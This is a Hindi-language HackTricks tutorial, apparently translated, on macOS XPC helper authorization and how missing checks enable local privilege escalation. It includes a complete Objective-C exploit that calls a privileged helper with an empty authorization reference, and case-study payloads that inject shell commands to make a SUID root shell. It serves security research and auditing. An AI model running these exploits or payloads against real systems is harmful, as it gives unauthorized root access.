# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>macOS XPC प्राधिकरण

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>XPC प्राधिकरण

Apple यह प्रमाणित करने का एक और तरीका भी प्रदान करता है कि कनेक्ट करने वाली प्रक्रिया के पास **उजागर की गई XPC विधि को कॉल करने की अनुमति** है।<sup>[[2]](#references)</sup>

जब किसी ऐप्लिकेशन को **विशेषाधिकार-प्राप्त उपयोगकर्ता के रूप में कार्रवाइयाँ निष्पादित** करनी होती हैं, तो ऐप को विशेषाधिकार-प्राप्त उपयोगकर्ता के रूप में चलाने के बजाय, आम तौर पर वह रूट के रूप में HelperTool को XPC सेवा के रूप में इंस्टॉल करता है, जिसे ऐप से वे कार्रवाइयाँ करने के लिए कॉल किया जा सकता है। हालाँकि, सेवा को कॉल करने वाले ऐप के पास पर्याप्त प्राधिकरण होना चाहिए।

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection हमेशा YES

इसका एक उदाहरण [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample) में मिल सकता है। `App/AppDelegate.m` में यह **कनेक्ट** करने की कोशिश **HelperTool** से करता है। और `HelperTool/HelperTool.m` में **`shouldAcceptNewConnection`** फ़ंक्शन पहले बताए गए किसी भी मानदंड की **जाँच नहीं करेगा**। यह हमेशा YES लौटाएगा:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

इस जाँच को सही तरीके से कॉन्फ़िगर करने के बारे में अधिक जानकारी के लिए:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>ऐप्लिकेशन अधिकार

हालाँकि, **HelperTool की किसी विधि को कॉल किए जाने पर कुछ प्राधिकरण प्रक्रिया होती है**।

ऐप शुरू होने के बाद `App/AppDelegate.m` का **`applicationDidFinishLaunching`** फ़ंक्शन एक खाली प्राधिकरण संदर्भ बनाएगा। यह हमेशा सफल होना चाहिए।\
इसके बाद, यह `setupAuthorizationRights` को कॉल करके उस प्राधिकरण संदर्भ में **कुछ अधिकार जोड़ने** की कोशिश करेगा:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

`Common/Common.m` का `setupAuthorizationRights` फ़ंक्शन ऐप्लिकेशन के अधिकारों को प्राधिकरण डेटाबेस `/var/db/auth.db` में संग्रहीत करेगा। ध्यान दें कि यह केवल वे अधिकार जोड़ेगा जो अभी डेटाबेस में नहीं हैं:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

ऐप्लिकेशन की अनुमतियाँ प्राप्त करने के लिए `enumerateRightsUsingBlock` फ़ंक्शन का उपयोग किया जाता है; ये अनुमतियाँ `commandInfo` में परिभाषित होती हैं:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

इसका अर्थ है कि इस प्रक्रिया के अंत में, `commandInfo` में घोषित अनुमतियाँ `/var/db/auth.db` में संग्रहीत होंगी। **हर उस विधि** के लिए जिसे **प्रमाणीकरण की आवश्यकता** होगी, डेटाबेस में **अनुमति का नाम** और **`kCommandKeyAuthRightDefault`** शामिल होते हैं। बाद वाला **बताता है कि यह अधिकार किसे मिल सकता है**।<sup>[[1]](#references)</sup>

यह बताने के लिए अलग-अलग दायरे हैं कि किसी अधिकार तक कौन पहुँच सकता है। इनमें से कुछ [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) में परिभाषित हैं (आप [इन सभी को यहाँ पा सकते हैं](https://www.dssw.co.uk/reference/authorization-rights/)), लेकिन संक्षेप में:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">नाम</th><th width="165">मान</th><th>विवरण</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>कोई भी</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>कोई नहीं</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>वर्तमान उपयोगकर्ता को एडमिन होना चाहिए (एडमिन समूह में)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>उपयोगकर्ता से प्रमाणित होने के लिए कहें।</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>उपयोगकर्ता से प्रमाणित होने के लिए कहें। उसे एडमिन होना चाहिए (एडमिन समूह में)।</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>नियम निर्दिष्ट करें</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>दाईं ओर कुछ अतिरिक्त टिप्पणियाँ निर्दिष्ट करें</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>अधिकारों का सत्यापन

`HelperTool/HelperTool.m` में **`readLicenseKeyAuthorization`** फ़ंक्शन **`checkAuthorization`** फ़ंक्शन को कॉल करके जाँचता है कि कॉल करने वाला **ऐसी विधि निष्पादित** करने के लिए अधिकृत है या नहीं। यह फ़ंक्शन जाँचेगा कि कॉल करने वाली प्रक्रिया द्वारा भेजे गए **authData** का **फ़ॉर्मैट सही** है या नहीं, और फिर यह जाँचेगा कि विशिष्ट विधि को कॉल करने का अधिकार पाने के लिए **क्या आवश्यक है**। यदि सब कुछ ठीक रहा, तो **लौटाया गया `error` `nil` होगा**]:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

उस विधि को कॉल करने का **अधिकार पाने की आवश्यकताएँ जाँचने** के लिए, `authorizationRightForCommand` पहले बताए गए **`commandInfo`** ऑब्जेक्ट की जाँच करता है। इसके बाद, यह **`AuthorizationCopyRights`** को कॉल करके जाँचता है कि **कॉलर के पास फ़ंक्शन को लागू करने के अधिकार हैं या नहीं** (ध्यान दें कि फ़्लैग उपयोगकर्ता के साथ सहभागिता की अनुमति देते हैं)।<sup>[[1]](#references)[[3]](#references)</sup>

इस मामले में, `readLicenseKeyAuthorization` फ़ंक्शन को कॉल करने के लिए `kCommandKeyAuthRightDefault` को `@kAuthorizationRuleClassAllow` परिभाषित किया गया है। इसलिए **कोई भी इसे कॉल कर सकता है**।

### <span class="translation-source-anchor" id="db-information"></span>DB की जानकारी

बताया गया था कि यह जानकारी `/var/db/auth.db` में संग्रहीत है। आप सभी संग्रहीत नियमों की सूची इस तरह देख सकते हैं:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

फिर, यह जानने के लिए कि किसे यह अधिकार प्राप्त हो सकता है, आप यह पढ़ सकते हैं:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>अनुमेय अधिकार

आप [**यहाँ**](https://www.dssw.co.uk/reference/authorization-rights/) **अनुमतियों के सभी कॉन्फ़िगरेशन** देख सकते हैं, लेकिन जिन संयोजनों के लिए उपयोगकर्ता से सहभागिता की आवश्यकता नहीं होगी, वे हैं:<sup>[[10]](#references)</sup>

1. **'उपयोगकर्ता-प्रमाणित करें': 'असत्य'**
   - यह सबसे सीधा विकल्प है। यदि इसे `false` पर सेट किया जाता है, तो इसका अर्थ है कि यह अधिकार पाने के लिए उपयोगकर्ता को प्रमाणीकरण देने की आवश्यकता नहीं है।
   - इसका उपयोग **नीचे दिए गए दो विकल्पों में से किसी एक के साथ मिलाकर या यह बताने के लिए किया जाता है कि उपयोगकर्ता किस समूह का सदस्य होना चाहिए**।
2. **'रूट-अनुमति': 'सही'**
   - यदि कोई उपयोगकर्ता रूट उपयोगकर्ता के रूप में काम कर रहा है (जिसके पास बढ़े हुए अधिकार होते हैं), और यह कुंजी `true` पर सेट है, तो रूट उपयोगकर्ता बिना अतिरिक्त प्रमाणीकरण के यह अधिकार पा सकता है। हालाँकि, आम तौर पर रूट उपयोगकर्ता का दर्जा पाने के लिए पहले से ही प्रमाणीकरण आवश्यक होता है, इसलिए अधिकांश उपयोगकर्ताओं के लिए यह "बिना प्रमाणीकरण" वाला मामला नहीं है।
3. **'सत्र-मालिक': 'सत्य'**
   - यदि इसे `true` पर सेट किया जाता है, तो सत्र का स्वामी (वर्तमान में लॉग-इन उपयोगकर्ता) यह अधिकार अपने-आप पा जाएगा। यदि उपयोगकर्ता पहले से लॉग-इन है, तो इससे अतिरिक्त प्रमाणीकरण की आवश्यकता नहीं रह सकती।
4. **'shared': 'true'**
   - यह कुंजी प्रमाणीकरण के बिना अधिकार नहीं देती। इसके बजाय, यदि इसे `true` पर सेट किया जाता है, तो इसका अर्थ है कि अधिकार का प्रमाणीकरण हो जाने के बाद उसे कई प्रक्रियाओं के बीच साझा किया जा सकता है, और हर प्रक्रिया को दोबारा प्रमाणीकरण कराने की आवश्यकता नहीं होगी। लेकिन अधिकार पहली बार देने के लिए फिर भी प्रमाणीकरण आवश्यक होगा, जब तक कि इसे `'authenticate-user': 'false'` जैसी अन्य कुंजियों के साथ न जोड़ा जाए।

दिलचस्प अधिकार पाने के लिए आप [**इस स्क्रिप्ट का उपयोग**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9) कर सकते हैं:

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>प्राधिकरण बायपास के मामले-अध्ययन

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: विशेषाधिकार प्राप्त Mach सेवा `com.acustica.HelperTool` हर कनेक्शन स्वीकार करती है और इसकी `checkAuthorization:` रूटीन `AuthorizationCopyRights(NULL, …)` को कॉल करती है, इसलिए 32-बाइट का कोई भी ब्लॉब स्वीकार हो जाता है। इसके बाद `executeCommand:authorization:withReply:`, हमलावर-नियंत्रित अल्पविराम से अलग की गई स्ट्रिंग्स को रूट के रूप में `NSTask` में भेजता है, जिससे इस तरह के पेलोड संभव हो जाते हैं:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

आसानी से SUID रूट शेल बना लें। विवरण [इस लेख](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/) में।<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – Plugin Alliance InstallationHelper**: श्रोता हमेशा YES लौटाता है और वही NULL `AuthorizationCopyRights` पैटर्न `checkAuthorization:` में दिखाई देता है। विधि `exchangeAppWithReply:` हमलावर के इनपुट को `system()` स्ट्रिंग में दो बार जोड़ती है, इसलिए `appPath` में शेल मेटाकैरेक्टर डालने से (जैसे `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) Mach सेवा `com.plugin-alliance.pa-installationhelper` के ज़रिए रूट के रूप में कोड निष्पादन संभव हो जाता है। ज़्यादा जानकारी [यहाँ](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)।<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Jamf Compliance Editor helper**: ऑडिट चलाने पर `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`, Mach सेवा `com.jamf.complianceeditor.helper` उजागर होती है, और `-executeScriptAt:arguments:then:` निर्यात होता है, जबकि कॉलर के `AuthorizationExternalForm` या कोड हस्ताक्षर की पुष्टि नहीं की जाती। एक साधारण एक्सप्लॉइट `AuthorizationCreate` से एक खाली रेफ़रेंस बनाता है, `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]` के साथ कनेक्ट करता है, और रूट के रूप में मनमाने बाइनरी निष्पादित करने के लिए इस विधि को कॉल करता है। रिवर्सिंग के पूरे नोट्स (PoC सहित) [Mykola Grymalyuk के लेख](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html) में।<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – FortiClient Mac helper**: FortiClient Mac 7.0.0–7.0.14, 7.2.0–7.2.8 और 7.4.0–7.4.2 में ऐसे गढ़े हुए XPC संदेश स्वीकार किए जाते थे जो प्राधिकरण जाँच से रहित एक विशेषाधिकार-प्राप्त हेल्पर तक पहुँचते थे। चूँकि हेल्पर अपने ही विशेषाधिकार-प्राप्त `AuthorizationRef` पर भरोसा करता था, इसलिए सेवा को संदेश भेज सकने वाला कोई भी स्थानीय उपयोगकर्ता उससे रूट के रूप में मनमाने कॉन्फ़िगरेशन बदलाव या कमांड निष्पादित करवा सकता था। विवरण [SentinelOne की सलाह का सारांश](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/) में।<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>तेज़ प्रारंभिक जाँच के सुझाव

- जब किसी ऐप में GUI और हेल्पर दोनों हों, तो उनकी कोड आवश्यकताओं की तुलना करें और जाँचें कि क्या `shouldAcceptNewConnection` श्रोता को `-setCodeSigningRequirement:` से सीमित करता है (या `SecCodeCopySigningInformation` से पुष्टि करता है)। जाँचों की कमी से अक्सर Jamf वाले मामले जैसे CWE-863 परिदृश्य पैदा होते हैं। एक त्वरित झलक कुछ ऐसी दिखती है:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- तुलना करें कि हेल्पर किस चीज़ को अधिकृत करने का *मानता* है और क्लाइंट क्या प्रदान करता है। रिवर्सिंग के दौरान, `AuthorizationCopyRights` पर ब्रेक लगाएँ और पुष्टि करें कि `AuthorizationRef`, हेल्पर के अपने विशेषाधिकार-प्राप्त संदर्भ के बजाय `AuthorizationCreateFromExternalForm` (क्लाइंट द्वारा प्रदान किया गया) से आया है; अन्यथा संभवतः आपको ऊपर दिए गए मामलों जैसा CWE-863 पैटर्न मिला है।

## <span class="translation-source-anchor" id="reversing-authorization"></span>Authorization की रिवर्सिंग

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>जाँचें कि EvenBetterAuthorization का उपयोग हो रहा है या नहीं

यदि आपको यह फ़ंक्शन मिले: **`[HelperTool checkAuthorization:command:]`** , तो संभवतः प्रक्रिया प्राधिकरण के लिए पहले बताए गए स्कीमा का उपयोग कर रही है:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

यदि यह फ़ंक्शन `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights`, और `AuthorizationFree` जैसे API कॉल करता है, तो यह [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154) पैटर्न का उपयोग कर रहा है।

**`/var/db/auth.db`** देखें कि क्या उपयोगकर्ता की भागीदारी के बिना किसी विशेषाधिकार-प्राप्त कार्रवाई को कॉल करने की अनुमति मिलना संभव है।

### <span class="translation-source-anchor" id="protocol-communication"></span>प्रोटोकॉल संचार

इसके बाद, XPC सेवा के साथ संचार स्थापित करने के लिए आपको प्रोटोकॉल स्कीमा ढूँढ़ना होगा।

फ़ंक्शन **`shouldAcceptNewConnection`** निर्यात किए जा रहे प्रोटोकॉल को दर्शाता है:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

इस मामले में, यह EvenBetterAuthorizationSample जैसा ही है, [**इस पंक्ति को देखें**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94)।

उपयोग किए गए प्रोटोकॉल का नाम जानने के बाद, इसके **हेडर की परिभाषा डंप करना** संभव है:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

अंत में, इससे संचार स्थापित करने के लिए हमें केवल **एक्सपोज़ की गई Mach Service का नाम** जानना होगा। इसे ढूँढ़ने के कई तरीके हैं:

- **`[HelperTool init]`** में, जहाँ आप इस्तेमाल की जा रही Mach Service देख सकते हैं:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- launchd plist में:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>एक्सप्लॉइट का उदाहरण

इस उदाहरण में बनाया गया है:

- फ़ंक्शनों वाले प्रोटोकॉल की परिभाषा
- पहुँच का अनुरोध करने के लिए इस्तेमाल होने वाला एक खाली auth
- XPC सेवा से एक कनेक्शन
- कनेक्शन सफल होने पर फ़ंक्शन को कॉल करना

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>दुरुपयोग किए गए अन्य XPC विशेषाधिकार हेल्पर

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Apple डेवलपर — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([GitHub पर मिरर](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple डेवलपर — Authorization Services](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple डेवलपर — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: Jamf Compliance Editor में विशेषाधिकार बढ़ाने की समस्या](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: FortiClient Mac में विशेषाधिकार बढ़ाने की खामी](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – macOS पर Aquarius Desktop में Acustica Audio HelperTool XPC Service के ज़रिए स्थानीय विशेषाधिकार वृद्धि](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – Plugin Alliance InstallationHelper XPC Service के ज़रिए स्थानीय विशेषाधिकार वृद्धि](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: Apple EndpointSecurity framework में विशेषाधिकार वृद्धि (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Apple ओपन सोर्स — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [प्राधिकरण अधिकार संदर्भ (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
